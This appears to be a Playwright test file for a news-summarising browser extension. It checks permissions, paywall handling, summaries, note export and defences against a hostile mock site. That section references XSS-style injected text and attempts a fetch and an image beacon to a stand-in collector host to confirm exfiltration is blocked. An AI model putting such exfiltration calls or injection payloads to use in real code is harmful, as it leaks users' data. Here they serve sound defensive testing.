// The News view end to end, on made-up news sites. Usage: node test/news.test.js [screenshotDir]
const fs = require('fs'), os = require('os'), path = require('path');
const { chromium } = require('playwright');
const { handleNews, LEDGER, PAY, EVIL, urlOf, HOSTS } = require('./mock-news');
const SRC = path.resolve(__dirname, '..'), SHOTS = process.argv[2];
let bad = 0;
const check = (ok, msg) => { console.log(`${ok ? 'PASS' : 'FAIL'}  ${msg}`); if (!ok) bad++; };
const sleep = ms => new Promise(r => setTimeout(r, ms));

(async () => {
  // Chrome's own permission window cannot be clicked from a test, so this copy already holds the
  // permission for the test sites and the panel's request for it is answered by a stand-in.
  const EXT = fs.mkdtempSync(path.join(os.tmpdir(), 'nskim-ext-'));
  for (const f of fs.readdirSync(SRC)) if (!/^(test|docs|.*\.(zip|md))$/.test(f)) fs.cpSync(path.join(SRC, f), path.join(EXT, f), { recursive: true });
  const m = JSON.parse(fs.readFileSync(path.join(EXT, 'manifest.json')));
  check(!m.host_permissions && !m.content_scripts && m.optional_host_permissions.length === 1, 'the real extension starts with access to no site at all');
  m.host_permissions = HOSTS.map(h => `https://${h}/*`);
  fs.writeFileSync(path.join(EXT, 'manifest.json'), JSON.stringify(m));
  const ctx = await chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), 'nskim-')), { channel: 'chromium', headless: true, args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`, '--no-proxy-server', '--host-resolver-rules=MAP * ~NOTFOUND'], deviceScaleFactor: SHOTS ? 2 : 1 });
  const asked = [];
  await ctx.route(/^https:/, async r => { const u = r.request().url(); asked.push(u); const x = handleNews(u); if (x.delay) await sleep(x.delay); await r.fulfill({ status: x.status || 200, contentType: 'text/html; charset=utf-8', body: x.body }); });
  const sw = ctx.serviceWorkers()[0] || await ctx.waitForEvent('serviceworker');
  const url = `chrome-extension://${sw.url().split('/')[2]}/panel.html`;

  const news = await ctx.newPage();
  await news.goto('https://www.dailyledger.test/');
  const panel = await ctx.newPage(), errors = [];
  panel.on('console', x => { if (x.type() === 'error') errors.push(x.text()); });
  panel.on('pageerror', e => errors.push(String(e)));
  await panel.setViewportSize({ width: 460, height: 1000 });
  await panel.addInitScript(() => {
    window.__ok = new Set(JSON.parse(sessionStorage.ok || '[]')); window.__requests = []; window.__answer = true;
    const host = o => new URL(o.replace('*.', 'www.').replace('/*', '/')).hostname;
    chrome.permissions.contains = async ({ origins }) => origins.every(o => window.__ok.has(host(o)));
    chrome.permissions.request = async ({ origins }) => { window.__requests.push(...origins); if (window.__answer) { origins.forEach(o => window.__ok.add(host(o))); sessionStorage.ok = JSON.stringify([...window.__ok]); } return window.__answer; };
  });
  await panel.goto(url); await panel.waitForSelector('.empty-state');
  const text = s => panel.textContent(s);
  const idle = () => panel.waitForFunction(() => !document.querySelector('#scanBtn').classList.contains('busy') && !SITE.reading, null, { timeout: 20000 });
  const go = async p => { await news.goto(p); await panel.bringToFront(); await sleep(600); await idle(); };
  const titles = () => panel.$$eval('.stories .art-title', x => x.map(e => e.textContent));
  const shot = async (name, width) => {
    await panel.setViewportSize({ width, height: 900 }); await sleep(200);
    const h = await panel.evaluate(() => { const m = document.querySelector('main'); m.scrollTop = 0; return m.scrollHeight - m.clientHeight + innerHeight; });
    await panel.setViewportSize({ width, height: Math.min(4000, Math.ceil(h)) }); await panel.mouse.move(0, 0); await sleep(1100);
    await panel.screenshot({ path: path.join(SHOTS, name + '.png') }); await panel.setViewportSize({ width: 460, height: 1000 });
  };

  // ---------- asking first
  check(await panel.$eval('[data-view="site"]', b => b.getAttribute('aria-selected') === 'true' && !b.previousElementSibling), 'News comes first'); await panel.waitForSelector('[data-act="scan"]');
  check(/Skim dailyledger\.test/.test(await text('.empty-state')) && /Allow/.test(await text('.empty-state .primary')), 'names the site in the next tab and asks before reading it');
  if (SHOTS) await shot('site-ask-narrow', 460);
  await panel.evaluate(() => { window.__answer = false; });
  await panel.click('.empty-state .primary'); await sleep(200);
  check(/cannot read/.test(await text('#notice')) && await panel.evaluate(() => !Object.keys(S.sites).length), 'a "no" is respected and explained');
  await panel.evaluate(() => { window.__answer = true; });

  // ---------- skimming a front page
  const tabs = ctx.pages().length; asked.length = 0;
  await panel.click('.empty-state .primary'); await panel.waitForSelector('.hero'); await idle();
  check(await panel.evaluate(() => window.__requests.every(o => o === 'https://*.dailyledger.test/*')), 'only this one site is requested');
  const list = await titles();
  check(list.length === LEDGER.length && LEDGER.every(a => list.includes(a.h)), `every story found once, junk links skipped (${list.length})`);
  check(ctx.pages().length === tabs, 'no tabs were opened');
  check(asked.filter(u => /\/2026\//.test(u)).length === LEDGER.length && new Set(asked).size === asked.length, 'each article was fetched once');
  const story = h => panel.evaluate(h => S.sites['dailyledger.test'].stories.find(a => a.title === h), h);
  const ferry = await story(LEDGER[0].h);
  console.log('  one-liner:', ferry.tldr, '\n  points:', ferry.points, '\n  next:', ferry.next);
  check(ferry.tldr === LEDGER[0].d && ferry.points.length >= 2, 'the summary leads with the standfirst and adds key points');
  const flat = LEDGER[0].t.join(' ');
  check(ferry.points.every(p => flat.includes(p.slice(8))) && !ferry.points.some(p => /newsletter/i.test(p)), 'every point is a sentence of the article, sign-up lines dropped');
  check((await story(LEDGER[2].h)).topic === 'Markets' && (await story(LEDGER[2].h)).label === 'pos' && (await story(LEDGER[1].h)).label === '', 'market news gets a tone, other news does not');
  const paid = await story(LEDGER[5].h);
  check(paid.locked && !paid.read && !/SECRET/.test(await panel.evaluate(() => JSON.stringify(S.sites))), 'a paid article is a preview only: hidden text in the page is never used');
  check((await story(LEDGER[6].h)).error && /Headline/.test(await text(`.art:has(.art-title:text("Island nations"))`)), 'a page that will not load keeps its headline');
  check(/6 read in full/.test(await text('.stats')), 'counts are honest: ' + (await text('.stats .stat')).replace(/\s+/g, ' '));

  await panel.click('.art:has(.art-title:text("Council approves")) .art-title');
  check(await panel.$('.art.open-kp .kp li b') && await panel.$('.art.open-kp .next'), 'a click opens key points with the figures in bold, and what is ahead');
  await panel.click('[data-act="open-all"]');
  check((await panel.$$('.art .kp')).length >= 5, '"Show all key points" opens them all');
  await panel.click('[data-act="open-all"]');
  await panel.click('.topics [data-topic="Science"]');
  check((await titles()).join() === LEDGER[3].h, 'topics filter the stories'); await panel.keyboard.press('Escape');
  await panel.keyboard.press('/'); await panel.keyboard.type('ferry');
  check((await titles()).every(t => /ferry/i.test(t)), 'the filter box works here too'); await panel.keyboard.press('Escape'); await panel.keyboard.press('Escape');
  if (SHOTS) { await shot('site-wide', 1240); await shot('site-narrow', 460); }

  asked.length = 0; await panel.keyboard.press('s'); await sleep(200); await idle();
  check(asked.filter(u => /\/2026\//.test(u)).length <= 2, `skimming again only fetches what is missing (${asked.length})`);

  // ---------- an article you open
  asked.length = 0; await go('https://www.dailyledger.test' + urlOf(LEDGER[0]));
  check(await panel.$('.summary') && /Riverton ferry operator to cut fares after record summer$/.test(await text('.summary h2')), 'opening an article summarises it by itself, without the site name in the title');
  check(asked.length === 1, 'using the page itself, with no extra request');
  if (SHOTS) await shot('article-narrow', 460);
  await go('https://www.dailyledger.test' + urlOf(LEDGER[5]));
  check(/Preview only/.test(await text('.summary')) && !/SECRET/.test(await text('.summary')), 'an open paid article: text the site hides from you is not used');

  // Obsidian
  await panel.evaluate(() => { navigator.clipboard.writeText = async t => { window.__copied = t; }; chrome.tabs.update = async (id, o) => { window.__opened = o.url; }; });
  await panel.click('.first [data-act="obsidian"]'); await panel.waitForFunction(() => window.__opened);
  let [md, link] = await panel.evaluate(() => [window.__copied, window.__opened]);
  check(/news\/briefing/.test(md) && /### \[Riverton ferry/.test(md) && /\*\*Looking ahead:\*\*/.test(md) && /## Headlines/.test(md), 'the whole skim saves to Obsidian');
  check(/^obsidian:\/\/new\?file=Skimline%2F/.test(link), 'into the briefings folder');
  await panel.click('.summary [data-act="copy"]'); md = await panel.evaluate(() => window.__copied);
  check(/news\/article/.test(md) && /^# Investigation/m.test(md), 'and a single article can be copied');
  await panel.reload(); await panel.waitForSelector('.hero');
  check((await titles()).length === LEDGER.length, 'the skim is still there after reopening the panel');

  // ---------- a subscription site
  asked.length = 0; await go('https://www.wsj.com/');
  check(/The Wall Street Journal/.test(await text('.empty-state')), 'the panel follows you to another site');
  await panel.click('.empty-state .primary'); await panel.waitForSelector('.hero'); await idle();
  check(asked.filter(u => /\/2026\//.test(u)).length === 0 && /Headlines and previews only/.test(await text('.section-note')), 'WSJ: nothing is read in the background, and the panel says why');
  check((await titles()).length === PAY.length, 'its headlines and previews are still skimmed');
  if (SHOTS) await shot('wsj-narrow', 460);
  await go('https://www.wsj.com' + urlOf(PAY[2]));
  console.log('  subscriber:', (await text('.summary')).replace(/\s+/g, ' '));
  check(!/Preview only/.test(await text('.summary')) && /(One of the officials left|The messages name three)/.test(await text('.summary')), 'a subscriber article shown on screen is summarised in full');
  await panel.click('#recent [data-site="dailyledger.test"]');
  check((await titles()).length === LEDGER.length, 'earlier sites are one click away');
  await panel.click('#recent [data-site="wsj.com"]'); await go('https://www.wsj.com/'); asked.length = 0;
  await panel.click('[data-act="read-behind"]'); await sleep(200); await idle();
  check(asked.filter(u => /\/2026\//.test(u)).length >= 4 && !/SECRET/.test(await panel.evaluate(() => JSON.stringify(S.sites['wsj.com']))), 'switching background reading on works, still without paid text');

  // ---------- a hostile site: its text tries to become code, in the panel and in your notes
  await go('https://www.evilnews.test/');
  await panel.click('.empty-state .primary'); await panel.waitForSelector('.hero'); await idle();
  await panel.click('[data-act="open-all"]');
  await go('https://www.evilnews.test' + urlOf(EVIL[0]));
  check(/<img src=x/.test(await text('.summary')) && !await panel.$('#main img, #main script, #main iframe, #main [onmouseover], #main a[href]'), 'hostile text shows up as plain text, never as page elements');
  check(await panel.evaluate(() => window.__pwned === undefined), 'none of its code ran');
  await panel.evaluate(() => { navigator.clipboard.writeText = async t => { window.__copied = t; }; });
  await panel.click('.summary [data-act="copy"]'); const n1 = await panel.evaluate(() => window.__copied);
  await panel.click('.first [data-act="copy"]'); const n2 = await panel.evaluate(() => window.__copied);
  const live = n => [/(?<!\\)[<`]/, /(?<!\\)!\[/, /%>/, /\]\([^)\s]*[[\]<]/].filter(re => re.test(n)).map(String);
  check(/^title: /m.test(n1) && !live(n1).length && !live(n2).length && /report number 2/.test(n2), 'and it cannot plant images, scripts or template commands in a saved note ' + live(n1 + n2));
  const sent = await panel.evaluate(() => fetch('https://collector.test/?q=holdings').then(() => 'sent', () => 'blocked'));
  const pic = await panel.evaluate(() => new Promise(r => { const i = new Image(); i.onload = () => r('sent'); i.onerror = () => r('blocked'); i.src = 'https://collector.test/p.png'; }));
  check(sent === 'blocked' && pic === 'blocked' && !asked.some(u => /^https:\/\/collector/.test(u)), 'the panel itself cannot send anything to the internet');
  errors.length = 0; // the blocked attempts above are logged on purpose

  // ---------- a site that refuses
  await go('https://www.grumpynews.test/'); asked.length = 0;
  await panel.click('.empty-state .primary'); await panel.waitForSelector('.hero'); await idle();
  check(asked.filter(u => /\/2026\//.test(u)).length <= 4 && /stopped answering/.test(await text('.section-note')), `it backs off when a site refuses (${asked.length} tries) and says so`);
  await go('chrome://version/').catch(() => {}); await sleep(300);
  await panel.keyboard.press('2'); check(await panel.$('.empty-state') && await panel.$eval('#recent', e => e.hidden), 'Portfolio is unaffected');
  check(!errors.length, `no console errors${errors.length ? ': ' + errors.join(' | ') : ''}`);
  await ctx.close(); fs.rmSync(EXT, { recursive: true });
  console.log(bad ? `\n${bad} check(s) failed` : '\nall any-site checks passed');
  process.exit(bad ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
